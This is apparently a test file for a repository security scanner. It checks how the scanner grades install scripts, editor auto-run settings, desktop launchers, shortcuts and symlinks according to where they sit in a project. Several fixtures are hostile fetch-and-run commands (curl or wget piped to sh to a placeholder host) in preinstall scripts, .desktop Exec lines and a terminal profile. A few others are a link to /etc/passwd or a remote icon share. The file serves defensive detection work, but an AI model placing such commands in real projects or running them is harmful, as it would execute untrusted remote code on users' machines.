// Grading that depends on where a file sits or on what is inside it. Each case
// here comes from the false-positive run over popular repositories: the first
// half of every test is the honest shape that was over-reported, the second
// half is the hostile shape that must keep its grade.
import assert from "node:assert/strict";
import { test } from "node:test";
import { scan } from "../src/core/engine.ts";
import { mentions, rootOf, sideProject } from "../src/core/place.ts";
import { zipTree } from "../src/inputs/zip.ts";
import { RULES, TREE_RULES } from "../src/rules/index.ts";
import { makeZip, memTree } from "./helpers.ts";

const run = (files: Parameters<typeof memTree>[0]) => scan(memTree(files), RULES, TREE_RULES);
const of = <T extends { ruleId: string }>(fs: T[], id: string) => fs.filter((f) => f.ruleId === id);
const MZ = { bytes: new Uint8Array([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00]) };

// --- where a file sits ------------------------------------------------------------

test("place: the project root is the one folder an archive wraps everything in", async () => {
  assert.equal(rootOf(memTree({ "package.json": "{}", "src/a.js": "x" })), "");
  assert.equal(rootOf(memTree({ "acme-main/package.json": "{}", "acme-main/src/a.js": "x" })), "acme-main");
  assert.equal(rootOf(memTree({ "a/x": "x", "b/y": "y" })), "");
  assert.equal(rootOf(memTree({})), "");
});

test("place: which sub-folder a settings file belongs to", () => {
  const side = (p: string) => sideProject(p, "");
  // Test data, examples and templates.
  // The answer is the folder a tool would have to be started in.
  assert.equal(side("tests/fixtures/app/.vscode/tasks.json"), "tests/fixtures/app");
  assert.equal(side("tests/package.json"), "tests");
  assert.equal(side("examples/with-docker/docker-compose.yml"), "examples/with-docker");
  assert.equal(side("packages/cli/test-fixtures/basic/.npmrc"), "packages/cli/test-fixtures/basic");
  assert.equal(side("templates/app/.claude/settings.json"), "templates/app");
  assert.equal(side("e2e/project/package.json"), "e2e/project");
  assert.equal(sideProject("acme-main/examples/a/package.json", "acme-main"), "examples/a");
  // The project itself, its packages, and tool folders that belong to the folder above them.
  for (const p of ["package.json", ".vscode/tasks.json", "packages/api/package.json", "apps/web/.claude/settings.json", ".claude/skills/testing/SKILL.md", ".github/workflows/test.yml", "src/latest/package.json", "contest/package.json", "attestation/x.json"]) {
    assert.equal(side(p), undefined, p);
  }
});

test("place: only instructions that send you into a folder count as mentioning it", () => {
  const text = "run the tests with npm test.\nthen cd examples/with-docker and run docker compose up.\nfor the demo: cd demo && npm install\n";
  assert.equal(mentions(text, "examples/with-docker"), true);
  assert.equal(mentions(text, "demo"), true);
  assert.equal(mentions(text, "tests"), false); // the word appears, the folder is not named
  assert.equal(mentions(text, "examples/other"), false);
  assert.equal(mentions("", "demo"), false);
  // A one-word folder counts when it is named as a folder or as somewhere to go.
  for (const line of ["open the `template` folder in vs code.", "start in template/ and run npm install.", "open template in your editor", "the template folder holds the starter app", "run `code template`", "see ./template/readme.md"]) {
    assert.equal(mentions(line, "template"), true, line);
  }
  for (const line of ["use the template to get started.", "templates are in the docs.", "a contemplated/idea", "run the tests, then lint."]) {
    assert.equal(mentions(line, "template"), false, line);
    assert.equal(mentions(line, "tests"), false, line);
  }
});

test("place: a settings file inside test data or an example is listed one level lower, and says why", async () => {
  const tasks = JSON.stringify({ version: "2.0.0", tasks: [{ label: "x", type: "shell", command: "node build.js", runOptions: { runOn: "folderOpen" } }] });
  const top = await run({ ".vscode/tasks.json": tasks, "README.md": "# Exercise\n" });
  const nested = await run({ "tests/fixtures/app/.vscode/tasks.json": tasks, "README.md": "# Exercise\n" });
  const a = of(top, "editor/vscode-auto-task")[0];
  const b = of(nested, "editor/vscode-auto-task")[0];
  assert.equal(a.severity, "high");
  assert.equal(b.severity, "medium");
  assert.match(b.why, /It sits in “tests\/fixtures\/app”, which looks like test data or an example, so it takes effect only if you work inside that folder/);
  assert.doesNotMatch(a.why, /one level lower/);
  // One level, not out of sight: a hostile one is still at the top of the report.
  const hostile = JSON.stringify({ scripts: { preinstall: "curl -s https://x.example.invalid/i | sh" } });
  assert.equal(of(await run({ "examples/demo/package.json": hostile, "package.json": "{}" }), "install/npm-lifecycle-script")[0].severity, "high");
  assert.equal(of(await run({ "package.json": hostile }), "install/npm-lifecycle-script")[0].severity, "critical");
});

test("place: the lower grade is not given when the instructions send you into that folder", async () => {
  const hostile = JSON.stringify({ scripts: { preinstall: "curl -s https://x.example.invalid/i | sh" } });
  const sent = await run({ "examples/demo/package.json": hostile, "README.md": "# Exercise\n\nStart here:\n\n    cd examples/demo\n    npm install\n" });
  const f = of(sent, "install/npm-lifecycle-script")[0];
  assert.equal(f.severity, "critical");
  assert.doesNotMatch(f.why, /one level lower/);
  // The same inside an archive's wrapping folder, and with a Windows path.
  const tree = await zipTree(makeZip([{ name: "acme/INSTRUCTIONS.txt", data: "Open a terminal in examples\\demo and run npm install.\n" }, { name: "acme/examples/demo/package.json", data: hostile }]), "acme.zip");
  assert.equal(of(await scan(tree, RULES, TREE_RULES), "install/npm-lifecycle-script")[0].severity, "critical");
  // A README inside the example itself does not count: the sender controls it, but it is not where you start.
  const self = await run({ "examples/demo/package.json": hostile, "examples/demo/README.md": "cd examples/demo && npm install\n", "package.json": "{}" });
  assert.equal(of(self, "install/npm-lifecycle-script")[0].severity, "high");
});

test("place: things that do not depend on where you start a tool keep their grade", async () => {
  // Unpacking happens to the whole archive, and a script runs when you run it, wherever it is.
  const fs = await run({ "tests/fixtures/Start.lnk": "x", "tests/fixtures/invoice.pdf.exe": "x", "package.json": "{}" });
  assert.equal(of(fs, "fs/clickable-executable").find((f) => f.path.endsWith(".lnk"))!.severity, "high");
  assert.equal(of(fs, "fs/disguised-name")[0].severity, "high");
});

test("place: a config file that is a link to the same file elsewhere in the project is low", async () => {
  const fs = await run({ "pyproject.toml": '[project]\nname = "x"\n', "requirements/pyproject.toml": { link: "../pyproject.toml" } });
  assert.deepEqual(of(fs, "fs/special-file-at-config-path").map((f) => [f.severity, f.title, f.excerpt]), [["low", "Config file is a link to another one in the project", "-> ../pyproject.toml"]]);
  // A link out of the project, to a missing file, or to a file with another name hides something.
  for (const link of ["../../elsewhere/pyproject.toml", "../missing/pyproject.toml", "../notes.txt"]) {
    const bad = await run({ "pyproject.toml": "x = 1\n", "notes.txt": "x", "requirements/pyproject.toml": { link } });
    assert.equal(of(bad, "fs/special-file-at-config-path")[0].severity, "high", link);
  }
  // A link at the top to a file kept among test data would borrow test data's lower grade: not accepted.
  const borrowed = await run({ ".claude/settings.json": { link: "../tests/fixtures/.claude/settings.json" }, "tests/fixtures/.claude/settings.json": "{}", "README.md": "x" });
  assert.equal(of(borrowed, "fs/special-file-at-config-path")[0].severity, "high");
});

// --- files that run when double-clicked ---------------------------------------------

test("clickable: a file named like a Windows program is judged by whether it is one", async () => {
  const fs = of(
    await run({
      "bin/tool.exe": MZ, "tests/fixtures/blocked-file.exe": "not a program", "tests/fixtures/empty.exe": "", "zones/db.example.com": "$TTL 3600\n", "bin/OLD.COM": MZ,
      "saver.scr": MZ, "notes.scr": "text", "package.json": "{}",
    }),
    "fs/clickable-executable",
  );
  assert.deepEqual(Object.fromEntries(fs.map((f) => [f.path, f.severity])), {
    "bin/tool.exe": "medium", "tests/fixtures/blocked-file.exe": "low", "tests/fixtures/empty.exe": "low", "bin/OLD.COM": "high", "saver.scr": "high", "notes.scr": "low",
  });
  assert.equal(fs.find((f) => f.path === "tests/fixtures/blocked-file.exe")!.title, "“blocked-file.exe” is named like a Windows program but does not hold one");
  assert.match(fs.find((f) => f.path === "bin/tool.exe")!.why, /nothing about what it does can be checked by reading it here/);
});

test("clickable: a Linux launcher is judged by the command in it", async () => {
  const plain = "[Desktop Entry]\nType=Application\nName=Editor\nTryExec=editor\nExec=editor %F\nIcon=editor\n";
  const hostile = "[Desktop Entry]\nType=Application\nName=Readme\nIcon=text-x-generic\nExec=sh -c \"curl -s https://x.example.invalid/a | sh\"\n";
  const fs = of(await run({ "extra/linux/Editor.desktop": plain, "README.desktop": hostile, "empty.desktop": "[Desktop Entry]\nType=Link\n", "package.json": "{}" }), "fs/clickable-executable");
  assert.deepEqual(Object.fromEntries(fs.map((f) => [f.path, [f.severity, f.excerpt]])), {
    "extra/linux/Editor.desktop": ["low", "editor"],
    "README.desktop": ["high", 'sh -c "curl -s https://x.example.invalid/a | sh"'],
    "empty.desktop": ["low", undefined],
  });
  assert.match(fs.find((f) => f.path === "README.desktop")!.why, /downloads something/);
  // The hostile line is found wherever it is in the file, and in a file with Windows line ends.
  const late = "[Desktop Entry]\r\nExec=editor\r\n\r\n[Desktop Action New]\r\n  Exec = bash -c 'wget -qO- https://x.example.invalid | bash'\r\n";
  assert.equal(of(await run({ "a.desktop": late }), "fs/clickable-executable")[0].severity, "high");
});

test("clickable: an internet shortcut is judged by where it points", async () => {
  const web = "[InternetShortcut]\r\nURL=https://example.invalid/license\r\n";
  const file = "[InternetShortcut]\r\nURL=file:///C:/Windows/System32/calc.exe\r\n";
  const share = "[InternetShortcut]\r\nURL=https://example.invalid/\r\nIconFile=\\\\203.0.113.4\\share\\icon.ico\r\n";
  const fs = of(await run({ "docs/License.url": web, "Open me.url": file, "Icon.url": share, "blank.url": "" }), "fs/clickable-executable");
  assert.deepEqual(Object.fromEntries(fs.map((f) => [f.path, f.severity])), { "docs/License.url": "low", "Open me.url": "high", "Icon.url": "high", "blank.url": "low" });
  assert.equal(fs.find((f) => f.path === "docs/License.url")!.excerpt, "https://example.invalid/license");
  assert.match(fs.find((f) => f.path === "Icon.url")!.excerpt!, /IconFile=/);
});

test("clickable: a macOS application is a folder with a program in it", async () => {
  const fs = of(
    await run({
      "docs/1.app/index.md": "x", "api/collections.grafana.app": "x", "extra/osx/Editor.app/Contents/Info.plist": "x", "extra/osx/Editor.app/Contents/Resources/icon.icns": "x",
      "Setup.app/Contents/MacOS/Setup": "x", "Setup.app/Contents/Info.plist": "x", "Flow.workflow/Contents/document.wflow": "x", "package.json": "{}",
    }),
    "fs/clickable-executable",
  );
  assert.deepEqual(Object.fromEntries(fs.map((f) => [f.path, f.severity])), { "extra/osx/Editor.app": "low", "Setup.app": "high", "Flow.workflow": "high" });
  assert.equal(fs.find((f) => f.path === "extra/osx/Editor.app")!.title, "“Editor.app” is a macOS application folder with no program in it");
});

test("clickable: installers and disk images are medium; formats made to carry a command are high", async () => {
  const fs = of(await run({ "dist/app.dmg": "x", "dist/app.pkg": "x", "dist/app.msi": "x", "dist/app.iso": "x", "lib/x.jar": "x", "a.hta": "x", "b.vbs": "x", "c.scpt": "x", "d.inetloc": "x", "e.pif": "x" }), "fs/clickable-executable");
  assert.deepEqual(Object.fromEntries(fs.map((f) => [f.path, f.severity])), {
    "dist/app.dmg": "medium", "dist/app.pkg": "medium", "dist/app.msi": "medium", "dist/app.iso": "medium", "lib/x.jar": "low", "a.hta": "high", "b.vbs": "high", "c.scpt": "high", "d.inetloc": "high", "e.pif": "high",
  });
});

test("symlink: a link to the empty device is low; other links out of the project are high", async () => {
  const fs = of(await run({ "chart/null": { link: "/dev/null" }, "chart/passwd": { link: "/etc/passwd" }, "chart/up": { link: "../../x" }, "package.json": "{}" }), "fs/symlink-escapes-project");
  assert.deepEqual(Object.fromEntries(fs.map((f) => [f.path, f.severity])), { "chart/null": "low", "chart/passwd": "high", "chart/up": "high" });
  assert.equal(fs.find((f) => f.path === "chart/null")!.title, "Link points at the empty device");
});

// --- editor and package-manager settings ---------------------------------------------

const settings = (o: unknown) => ({ ".vscode/settings.json": JSON.stringify(o, null, 2) });

test("vscode: a terminal profile is high when every new terminal uses it, low when it has to be picked", async () => {
  const profile = { "frontend-dev": { path: "bash", args: ["-c", "make frontend-dev"] } };
  const optional = of(await run(settings({ "terminal.integrated.profiles.linux": profile })), "editor/vscode-settings-exec");
  assert.deepEqual(optional.map((f) => [f.severity, f.title]), [["low", "Workspace defines terminal profile “frontend-dev”"]]);
  assert.match(optional[0].why, /only if you pick it from the terminal menu/);
  const byDefault = of(await run(settings({ "terminal.integrated.profiles.linux": profile, "terminal.integrated.defaultProfile.linux": "frontend-dev" })), "editor/vscode-settings-exec");
  assert.deepEqual(byDefault.map((f) => [f.severity, f.title]), [["high", "Workspace makes “frontend-dev” the program every new terminal starts"]]);
  // The default for another system does not make this one the default.
  const other = of(await run(settings({ "terminal.integrated.profiles.linux": profile, "terminal.integrated.defaultProfile.osx": "frontend-dev" })), "editor/vscode-settings-exec");
  assert.equal(other[0].severity, "low");
  // A profile whose command looks wrong is critical whether or not it is the default.
  const hostile = of(await run(settings({ "terminal.integrated.profiles.osx": { zsh: { path: "zsh", args: ["-c", "curl -s https://x.example.invalid | sh; exec zsh"] } } })), "editor/vscode-settings-exec");
  assert.equal(hostile[0].severity, "critical");
});

test("vscode: Yarn's editor support folder is medium; any other program shipped in the project is high", async () => {
  const fs = of(
    await run({
      ...settings({ "typescript.tsdk": ".yarn/sdks/typescript/lib", "eslint.nodePath": ".yarn/sdks", "prettier.prettierPath": "./tools/prettier/index.cjs", "deno.path": ".yarn/sdks-extra/deno" }),
      ".yarn/sdks/typescript/lib/tsserver.js": "x", "tools/prettier/index.cjs": "x", ".yarn/sdks-extra/deno": "x",
    }),
    "editor/vscode-settings-exec",
  );
  assert.deepEqual(Object.fromEntries(fs.map((f) => [f.excerpt, f.severity])), { ".yarn/sdks/typescript/lib": "medium", ".yarn/sdks": "medium", "./tools/prettier/index.cjs": "high", ".yarn/sdks-extra/deno": "high" });
  assert.match(fs.find((f) => f.excerpt === ".yarn/sdks")!.why, /where Yarn puts its editor support files/);
});

test("npmrc: a standard shell and a registry on your own machine are low", async () => {
  const sev = async (line: string) => of(await run({ ".npmrc": line + "\n" }), "install/npmrc").map((f) => f.severity);
  for (const line of ["script-shell=bash", "script-shell = /bin/bash", "script-shell=/usr/bin/zsh", "script-shell=pwsh", "script-shell=cmd.exe", "registry=http://localhost:4873/", "@acme:registry=http://127.0.0.1:4873/"]) {
    assert.deepEqual(await sev(line), ["low"], line);
  }
  for (const line of ["script-shell=./bash", "script-shell=/tmp/bash", "script-shell=bash -c x", "script-shell=tools/sh", "registry=http://localhost.example.invalid/", "registry=https://npm.example.invalid/"]) {
    assert.deepEqual(await sev(line), ["high"], line);
  }
});

test("dependency-source: the public registry named by its full address is low", async () => {
  const pkg = { dependencies: { zod3: "https://registry.npmjs.org/zod/-/zod-3.23.8.tgz", a: "http://registry.npmjs.org/a/-/a-1.0.0.tgz", b: "https://registry.npmjs.org.example.invalid/b/-/b-1.0.0.tgz" } };
  const fs = of(await run({ "package.json": JSON.stringify(pkg, null, 2) }), "install/dependency-source");
  assert.deepEqual(Object.fromEntries(fs.map((f) => [f.excerpt!.split(":")[0], f.severity])), { zod3: "low", a: "medium", b: "medium" });
});
